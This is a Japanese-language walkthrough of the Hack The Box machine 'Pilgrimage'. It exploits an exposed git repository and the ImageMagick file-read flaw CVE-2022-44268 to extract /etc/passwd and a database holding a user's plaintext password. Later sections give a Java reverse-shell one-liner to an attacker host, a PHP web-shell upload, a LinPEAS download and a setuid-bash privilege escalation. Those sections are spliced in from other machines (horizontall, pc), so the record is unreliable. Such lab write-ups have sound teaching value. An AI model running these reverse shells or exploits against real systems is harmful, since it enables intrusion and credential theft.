# Machine - Pilgrimage

　　
## port scan

git リポジトリがあるみたい。


```text
┌──(kali㉿kali)-[~/htb/pilgrimage]
└─$ nmap  -Pn -p- --min-rate 5000 -oN nmapall.txt pilgrimage.htb   
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2023-08-12 05:33 EDT
Nmap scan report for pilgrimage.htb (10.10.11.219)
Host is up (0.28s latency).
Not shown: 65449 filtered ports, 84 closed ports
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 38.12 seconds


┌──(kali㉿kali)-[~/htb/pilgrimage]
└─$ nmap  -sV -sC -Pn -p 22,80  pilgrimage.htb 
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2023-08-12 07:03 EDT
Nmap scan report for pilgrimage.htb (10.10.11.219)
Host is up (0.29s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey: 
|   3072 20:be:60:d2:95:f6:28:c1:b7:e9:e8:17:06:f1:68:f3 (RSA)
|   256 0e:b6:a6:a8:c9:9b:41:73:74:6e:70:18:0d:5f:e0:af (ECDSA)
|_  256 d1:4e:29:3c:70:86:69:b4:d7:2c:c8:0b:48:6e:98:04 (ED25519)
80/tcp open  http    nginx 1.18.0
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
| http-git: 
|   10.10.11.219:80/.git/
|     Git repository found!
|     Repository description: Unnamed repository; edit this file 'description' to name the...
|_    Last commit message: Pilgrimage image shrinking service initial commit. # Please ...
|_http-server-header: nginx/1.18.0
|_http-title: Pilgrimage - Shrink Your Images
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 17.04 seconds
                                                              


UDP
$ sudo nmap -sU -top-ports 20 sau.htb
PORT      STATE         SERVICE
53/udp    closed        domain
67/udp    open|filtered dhcps
68/udp    open|filtered dhcpc
69/udp    closed        tftp
123/udp   closed        ntp
135/udp   closed        msrpc
137/udp   open|filtered netbios-ns
138/udp   closed        netbios-dgm
139/udp   closed        netbios-ssn
161/udp   closed        snmp
162/udp   closed        snmptrap
445/udp   closed        microsoft-ds
500/udp   closed        isakmp
514/udp   closed        syslog
520/udp   closed        route
631/udp   closed        ipp
1434/udp  closed        ms-sql-m
1900/udp  closed        upnp
4500/udp  closed        nat-t-ike
49152/udp closed        unknown
```


## Access

### HTTPにアクセスする

画像をアップロードすると、圧縮してリンクを生成するサービスのようだ。
サーバ側はPHPで実装されている。

ファイルをアップロードして、リバースシェルを取れないか試したい。

## gitクローン

[git-dumper](https://github.com/arthaud/git-dumper)でクローンできる。


```
┌──(kali㉿kali)-[~/htb/pilgrimage]   
└─$ git-dumper http://pilgrimage.htb/.git src     
```

中のコードを見ると、image magicで指定サイズにconvertしているコードになっている。

image magicの実行ファイルもあった。

```
┌──(kali㉿kali)-[~/htb/pilgrimage/src]
└─$ ./magick --version
Version: ImageMagick 7.1.0-49 beta Q16-HDRI x86_64 c243c9281:20220911 https://imagemagick.org
Copyright: (C) 1999 ImageMagick Studio LLC
License: https://imagemagick.org/script/license.php
Features: Cipher DPC HDRI OpenMP(4.5) 
Delegates (built-in): bzlib djvu fontconfig freetype jbig jng jpeg lcms lqr lzma openexr png raqm tiff webp x xml zlib
Compiler: gcc (7.5)
```

# CVE-2022-44268

- CVE-2022-44268: ImageMagick 7.1.0-49 is vulnerable to Information Disclosure. When it parses a PNG image (e.g., for resize), the resulting image could have embedded the content of an arbitrary remote file (if the ImageMagick binary has permissions to read it).
https://www.metabaseq.com/imagemagick-zero-days/

PoCは下記にあった。このスクリプトでpngを生成して、
サーバ上でconvertさせると、任意のファイルを読み出しできるとのこと。
https://github.com/voidz0r/CVE-2022-44268

上記githubのreadmeの通り、下記でpngファイルを生成して、
サイトにアップロードした。

```
cargo run "/etc/passwd"
```

変換後の画像をダウンロードして、identifyを掛けた。

```
identify -verbose program/64d7757bda41c.png

726f6f743a783a303a303a726f6f743a2f726f6f743a2f62696e2f626173680a6461656d
6f6e3a783a313a313a6461656d6f6e3a2f7573722f7362696e3a2f7573722f7362696e2f
6e6f6c6f67696e0a62696e3a783a323a323a62696e3a2f62696e3a2f7573722f7362696e
2f6e6f6c6f67696e0a7379733a783a333a333a7379733a2f6465763a2f7573722f736269
6e2f6e6f6c6f67696e0a73796e633a783a343a36353533343a73796e633a2f62696e3a2f
62696e2f73796e630a67616d65733a783a353a36303a67616d65733a2f7573722f67616d
65733a2f7573722f7362696e2f6e6f6c6f67696e0a6d616e3a783a363a31323a6d616e3a
2f7661722f63616368652f6d616e3a2f7573722f7362696e2f6e6f6c6f67696e0a6c703a
783a373a373a6c703a2f7661722f73706f6f6c2f6c70643a2f7573722f7362696e2f6e6f
6c6f67696e0a6d61696c3a783a383a383a6d61696c3a2f7661722f6d61696c3a2f757372
2f7362696e2f6e6f6c6f67696e0a6e6577733a783a393a393a6e6577733a2f7661722f73
706f6f6c2f6e6577733a2f7573722f7362696e2f6e6f6c6f67696e0a757563703a783a31
303a31303a757563703a2f7661722f73706f6f6c2f757563703a2f7573722f7362696e2f
6e6f6c6f67696e0a70726f78793a783a31333a31333a70726f78793a2f62696e3a2f7573
722f7362696e2f6e6f6c6f67696e0a7777772d646174613a783a33333a33333a7777772d
646174613a2f7661722f7777773a2f7573722f7362696e2f6e6f6c6f67696e0a6261636b
75703a783a33343a33343a6261636b75703a2f7661722f6261636b7570733a2f7573722f
7362696e2f6e6f6c6f67696e0a6c6973743a783a33383a33383a4d61696c696e67204c69
7374204d616e616765723a2f7661722f6c6973743a2f7573722f7362696e2f6e6f6c6f67
696e0a6972633a783a33393a33393a697263643a2f72756e2f697263643a2f7573722f73
62696e2f6e6f6c6f67696e0a676e6174733a783a34313a34313a476e617473204275672d
5265706f7274696e672053797374656d202861646d696e293a2f7661722f6c69622f676e
6174733a2f7573722f7362696e2f6e6f6c6f67696e0a6e6f626f64793a783a3635353334
3a36353533343a6e6f626f64793a2f6e6f6e6578697374656e743a2f7573722f7362696e
2f6e6f6c6f67696e0a5f6170743a783a3130303a36353533343a3a2f6e6f6e6578697374
656e743a2f7573722f7362696e2f6e6f6c6f67696e0a73797374656d642d6e6574776f72
6b3a783a3130313a3130323a73797374656d64204e6574776f726b204d616e6167656d65
6e742c2c2c3a2f72756e2f73797374656d643a2f7573722f7362696e2f6e6f6c6f67696e
0a73797374656d642d7265736f6c76653a783a3130323a3130333a73797374656d642052
65736f6c7665722c2c2c3a2f72756e2f73797374656d643a2f7573722f7362696e2f6e6f
6c6f67696e0a6d6573736167656275733a783a3130333a3130393a3a2f6e6f6e65786973
74656e743a2f7573722f7362696e2f6e6f6c6f67696e0a73797374656d642d74696d6573
796e633a783a3130343a3131303a73797374656d642054696d652053796e6368726f6e69
7a6174696f6e2c2c2c3a2f72756e2f73797374656d643a2f7573722f7362696e2f6e6f6c
6f67696e0a656d696c793a783a313030303a313030303a656d696c792c2c2c3a2f686f6d
652f656d696c793a2f62696e2f626173680a73797374656d642d636f726564756d703a78
3a3939393a3939393a73797374656d6420436f72652044756d7065723a2f3a2f7573722f
7362696e2f6e6f6c6f67696e0a737368643a783a3130353a36353533343a3a2f72756e2f
737368643a2f7573722f7362696e2f6e6f6c6f67696e0a5f6c617572656c3a783a393938
3a3939383a3a2f7661722f6c6f672f6c617572656c3a2f62696e2f66616c73650a
```

[CyberChef](https://gchq.github.io/CyberChef/#recipe=From_Hex('Auto')&input=NzI2ZjZmNzQzYTc4M2EzMDNhMzAzYTcyNmY2Zjc0M2EyZjcyNmY2Zjc0M2EyZjYyNjk2ZTJmNjI2MTczNjgwYTY0NjE2NTZkCjZmNmUzYTc4M2EzMTNhMzEzYTY0NjE2NTZkNmY2ZTNhMmY3NTczNzIyZjczNjI2OTZlM2EyZjc1NzM3MjJmNzM2MjY5NmUyZgo2ZTZmNmM2ZjY3Njk2ZTBhNjI2OTZlM2E3ODNhMzIzYTMyM2E2MjY5NmUzYTJmNjI2OTZlM2EyZjc1NzM3MjJmNzM2MjY5NmUKMmY2ZTZmNmM2ZjY3Njk2ZTBhNzM3OTczM2E3ODNhMzMzYTMzM2E3Mzc5NzMzYTJmNjQ2NTc2M2EyZjc1NzM3MjJmNzM2MjY5CjZlMmY2ZTZmNmM2ZjY3Njk2ZTBhNzM3OTZlNjMzYTc4M2EzNDNhMzYzNTM1MzMzNDNhNzM3OTZlNjMzYTJmNjI2OTZlM2EyZgo2MjY5NmUyZjczNzk2ZTYzMGE2NzYxNmQ2NTczM2E3ODNhMzUzYTM2MzAzYTY3NjE2ZDY1NzMzYTJmNzU3MzcyMmY2NzYxNmQKNjU3MzNhMmY3NTczNzIyZjczNjI2OTZlMmY2ZTZmNmM2ZjY3Njk2ZTBhNmQ2MTZlM2E3ODNhMzYzYTMxMzIzYTZkNjE2ZTNhCjJmNzY2MTcyMmY2MzYxNjM2ODY1MmY2ZDYxNmUzYTJmNzU3MzcyMmY3MzYyNjk2ZTJmNmU2ZjZjNmY2NzY5NmUwYTZjNzAzYQo3ODNhMzczYTM3M2E2YzcwM2EyZjc2NjE3MjJmNzM3MDZmNmY2YzJmNmM3MDY0M2EyZjc1NzM3MjJmNzM2MjY5NmUyZjZlNmYKNmM2ZjY3Njk2ZTBhNmQ2MTY5NmMzYTc4M2EzODNhMzgzYTZkNjE2OTZjM2EyZjc2NjE3MjJmNmQ2MTY5NmMzYTJmNzU3MzcyCjJmNzM2MjY5NmUyZjZlNmY2YzZmNjc2OTZlMGE2ZTY1Nzc3MzNhNzgzYTM5M2EzOTNhNmU2NTc3NzMzYTJmNzY2MTcyMmY3Mwo3MDZmNmY2YzJmNmU2NTc3NzMzYTJmNzU3MzcyMmY3MzYyNjk2ZTJmNmU2ZjZjNmY2NzY5NmUwYTc1NzU2MzcwM2E3ODNhMzEKMzAzYTMxMzAzYTc1NzU2MzcwM2EyZjc2NjE3MjJmNzM3MDZmNmY2YzJmNzU3NTYzNzAzYTJmNzU3MzcyMmY3MzYyNjk2ZTJmCjZlNmY2YzZmNjc2OTZlMGE3MDcyNmY3ODc5M2E3ODNhMzEzMzNhMzEzMzNhNzA3MjZmNzg3OTNhMmY2MjY5NmUzYTJmNzU3Mwo3MjJmNzM2MjY5NmUyZjZlNmY2YzZmNjc2OTZlMGE3Nzc3NzcyZDY0NjE3NDYxM2E3ODNhMzMzMzNhMzMzMzNhNzc3Nzc3MmQKNjQ2MTc0NjEzYTJmNzY2MTcyMmY3Nzc3NzczYTJmNzU3MzcyMmY3MzYyNjk2ZTJmNmU2ZjZjNmY2NzY5NmUwYTYyNjE2MzZiCjc1NzAzYTc4M2EzMzM0M2EzMzM0M2E2MjYxNjM2Yjc1NzAzYTJmNzY2MTcyMmY2MjYxNjM2Yjc1NzA3MzNhMmY3NTczNzIyZgo3MzYyNjk2ZTJmNmU2ZjZjNmY2NzY5NmUwYTZjNjk3Mzc0M2E3ODNhMzMzODNhMzMzODNhNGQ2MTY5NmM2OTZlNjcyMDRjNjkKNzM3NDIwNGQ2MTZlNjE2NzY1NzIzYTJmNzY2MTcyMmY2YzY5NzM3NDNhMmY3NTczNzIyZjczNjI2OTZlMmY2ZTZmNmM2ZjY3CjY5NmUwYTY5NzI2MzNhNzgzYTMzMzkzYTMzMzkzYTY5NzI2MzY0M2EyZjcyNzU2ZTJmNjk3MjYzNjQzYTJmNzU3MzcyMmY3Mwo2MjY5NmUyZjZlNmY2YzZmNjc2OTZlMGE2NzZlNjE3NDczM2E3ODNhMzQzMTNhMzQzMTNhNDc2ZTYxNzQ3MzIwNDI3NTY3MmQKNTI2NTcwNmY3Mjc0Njk2ZTY3MjA1Mzc5NzM3NDY1NmQyMDI4NjE2NDZkNjk2ZTI5M2EyZjc2NjE3MjJmNmM2OTYyMmY2NzZlCjYxNzQ3MzNhMmY3NTczNzIyZjczNjI2OTZlMmY2ZTZmNmM2ZjY3Njk2ZTBhNmU2ZjYyNmY2NDc5M2E3ODNhMzYzNTM1MzMzNAozYTM2MzUzNTMzMzQzYTZlNmY2MjZmNjQ3OTNhMmY2ZTZmNmU2NTc4Njk3Mzc0NjU2ZTc0M2EyZjc1NzM3MjJmNzM2MjY5NmUKMmY2ZTZmNmM2ZjY3Njk2ZTBhNWY2MTcwNzQzYTc4M2EzMTMwMzAzYTM2MzUzNTMzMzQzYTNhMmY2ZTZmNmU2NTc4Njk3Mzc0CjY1NmU3NDNhMmY3NTczNzIyZjczNjI2OTZlMmY2ZTZmNmM2ZjY3Njk2ZTBhNzM3OTczNzQ2NTZkNjQyZDZlNjU3NDc3NmY3Mgo2YjNhNzgzYTMxMzAzMTNhMzEzMDMyM2E3Mzc5NzM3NDY1NmQ2NDIwNGU2NTc0Nzc2ZjcyNmIyMDRkNjE2ZTYxNjc2NTZkNjUKNmU3NDJjMmMyYzNhMmY3Mjc1NmUyZjczNzk3Mzc0NjU2ZDY0M2EyZjc1NzM3MjJmNzM2MjY5NmUyZjZlNmY2YzZmNjc2OTZlCjBhNzM3OTczNzQ2NTZkNjQyZDcyNjU3MzZmNmM3NjY1M2E3ODNhMzEzMDMyM2EzMTMwMzMzYTczNzk3Mzc0NjU2ZDY0MjA1Mgo2NTczNmY2Yzc2NjU3MjJjMmMyYzNhMmY3Mjc1NmUyZjczNzk3Mzc0NjU2ZDY0M2EyZjc1NzM3MjJmNzM2MjY5NmUyZjZlNmYKNmM2ZjY3Njk2ZTBhNmQ2NTczNzM2MTY3NjU2Mjc1NzMzYTc4M2EzMTMwMzMzYTMxMzAzOTNhM2EyZjZlNmY2ZTY1Nzg2OTczCjc0NjU2ZTc0M2EyZjc1NzM3MjJmNzM2MjY5NmUyZjZlNmY2YzZmNjc2OTZlMGE3Mzc5NzM3NDY1NmQ2NDJkNzQ2OTZkNjU3Mwo3OTZlNjMzYTc4M2EzMTMwMzQzYTMxMzEzMDNhNzM3OTczNzQ2NTZkNjQyMDU0Njk2ZDY1MjA1Mzc5NmU2MzY4NzI2ZjZlNjkKN2E2MTc0Njk2ZjZlMmMyYzJjM2EyZjcyNzU2ZTJmNzM3OTczNzQ2NTZkNjQzYTJmNzU3MzcyMmY3MzYyNjk2ZTJmNmU2ZjZjCjZmNjc2OTZlMGE2NTZkNjk2Yzc5M2E3ODNhMzEzMDMwMzAzYTMxMzAzMDMwM2E2NTZkNjk2Yzc5MmMyYzJjM2EyZjY4NmY2ZAo2NTJmNjU2ZDY5NmM3OTNhMmY2MjY5NmUyZjYyNjE3MzY4MGE3Mzc5NzM3NDY1NmQ2NDJkNjM2ZjcyNjU2NDc1NmQ3MDNhNzgKM2EzOTM5MzkzYTM5MzkzOTNhNzM3OTczNzQ2NTZkNjQyMDQzNmY3MjY1MjA0NDc1NmQ3MDY1NzIzYTJmM2EyZjc1NzM3MjJmCjczNjI2OTZlMmY2ZTZmNmM2ZjY3Njk2ZTBhNzM3MzY4NjQzYTc4M2EzMTMwMzUzYTM2MzUzNTMzMzQzYTNhMmY3Mjc1NmUyZgo3MzczNjg2NDNhMmY3NTczNzIyZjczNjI2OTZlMmY2ZTZmNmM2ZjY3Njk2ZTBhNWY2YzYxNzU3MjY1NmMzYTc4M2EzOTM5MzgKM2EzOTM5MzgzYTNhMmY3NjYxNzIyZjZjNmY2NzJmNmM2MTc1NzI2NTZjM2EyZjYyNjk2ZTJmNjY2MTZjNzM2NTBh) でFrom Hexで変換した結果、
いい感じに読み取れている。

root, emily の２アカウントあるみたいだ。

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:102:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:109::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:104:110:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
emily:x:1000:1000:emily,,,:/home/emily:/bin/bash
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
_laurel:x:998:998::/var/log/laurel:/bin/false
```

login.phpをみると、
/var/db/pilgrimage がDBのバイナリイメージみたいだ。
このファイルの中身を取得してみる。

```php
  $db = new PDO('sqlite:/var/db/pilgrimage');                
  $stmt = $db->prepare("SELECT * FROM users WHERE username = ? and password = ?");    
  $stmt->execute(array($username,$password));    
```

再度、同じ方法で画像を作って、変換後の画像を解析する。
```
┌──(kali㉿kali)-[~/htb/pilgrimage/CVE-2022-44268]   
└─$ cargo run "/var/db/pilgrimage" 

┌──(kali㉿kali)-[~/htb/pilgrimage]
└─$ identify -verbose conv_db.png 
```

emily/abigchonkyboi123 という組み合わせであることがわかった。

## Foothold
### Reverse shellを試してみる。
ローカルマシン側で #netcat でリッスンさせる。
```text
//ローカルマシン
$ nc -lnvp 8000
```
[Reverse Shell Cheat She␀␀␀et](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  に色々な言語のReverse Shellがあるので、これをサーバ側で実行させる。


```text
String host="10.0.0.1";
int port=8000;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```


### phpのリバースシェル
#PHP の #Reverseshell は
```/usr/share/webshells/php/php-reverse-shell.php```にあるファイルを使う。

上記ファイルのIP/portを自身のIPと適当なポートにして
アップロードする。

Attacker側でncを使ってリッスンしておいて、下記URLにアクセスして、
リバースシェルを取ることができる。
```http://10.129.41.80/uploads/php-reverse-shell.php```

### 使いやすいシェル

```
python3 -c'import pty;pty.spawn("/bin/bash")'
```

## 管理者権限を取得

### LinPEAS

権限昇格のための情報を収集する #LinPEAS [github](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS) を実行する。

strapiサーバにはDNSがないので、kaliローカルに置いたファイルをwgetしてもっていく。

```
kali $ wget https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/linpeas.sh

kali $ python3 -m http.server 8000

strapi@horizontall:/tmp$ wget http://10.10.14.3:8000/linpeas.sh
strapi@horizontall:/tmp$ chmod +x linpeas.sh
strapi@horizontall:/tmp$ ./linpeas.sh

```

```
# Output to file
./linpeas.sh -a > /dev/shm/linpeas.txt #Victim
less -r /dev/shm/linpeas.txt #Read with colors
```

### WinPEAS
#WinPEAS というツールをvictim上で実行すると、エスカレーションするための各種情報を表示することができる。
実行結果のうち、赤文字になっている箇所が脆弱性があり、権限昇格できる情報とのこと。

[WinPEASの実行ファイル](https://github.com/carlospolop/PEASS-ng/blob/master/winPEAS/winPEASexe/binaries/x64/Release/winPEASx64.exe)l

[WinPEASの詳細説明](https://book.hacktricks.xyz/windows/windows-local-privilege-escalation)


### viの権限昇格
[viの権限昇格を紹介しているサイト](https://gtfobins.github.io/gtfobins/vi/#sudo)がのっていて、それを実行すると良かった。
[GTFOBins](https://gtfobins.github.io/)というLinuxコマンドの権限バイパスをする手法がまとまっていた。

### bashのセットUIDビット

```
chmod u+s /usr/bin/bash
```

-pオプションをつけることで、bashの所有者rootとしてログインできる。
```victim
sau@pc:~$ bash -p
bash-5.0# 
```